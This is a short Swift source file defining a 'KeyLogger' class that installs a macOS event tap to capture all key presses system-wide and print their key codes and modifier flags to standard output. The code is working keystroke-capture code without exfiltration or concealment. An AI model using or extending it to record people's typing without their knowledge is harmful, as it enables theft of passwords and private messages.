import Foundation
import CoreGraphics

final class KeyLogger {
    private static let callback: CGEventTapCallBack = { _, type, event, _ in
        if type == .keyDown {
            let keyCode = event.getIntegerValueField(.keyboardEventKeycode)
            let flags = event.flags.rawValue
            print(String(format: "KEY %d FLAGS 0x%llX", keyCode, flags))
            fflush(stdout)
        }
        return Unmanaged.passUnretained(event)
    }

    private var tap: CFMachPort?
    private var source: CFRunLoopSource?

    @discardableResult
    func start() -> Bool {
        let mask: CGEventMask = 1 << CGEventType.keyDown.rawValue
        guard let port = CGEvent.tapCreate(
            tap: .cghidEventTap,
            place: .headInsertEventTap,
            options: .defaultTap,
            eventsOfInterest: mask,
            callback: Self.callback,
            userInfo: nil
        ) else { return false }
        tap = port
        source = CFMachPortCreateRunLoopSource(kCFAllocatorDefault, port, 0)
        if let source { CFRunLoopAddSource(CFRunLoopGetMain(), source, .defaultMode) }
        CGEvent.tapEnable(tap: port, enable: true)
        return true
    }
}
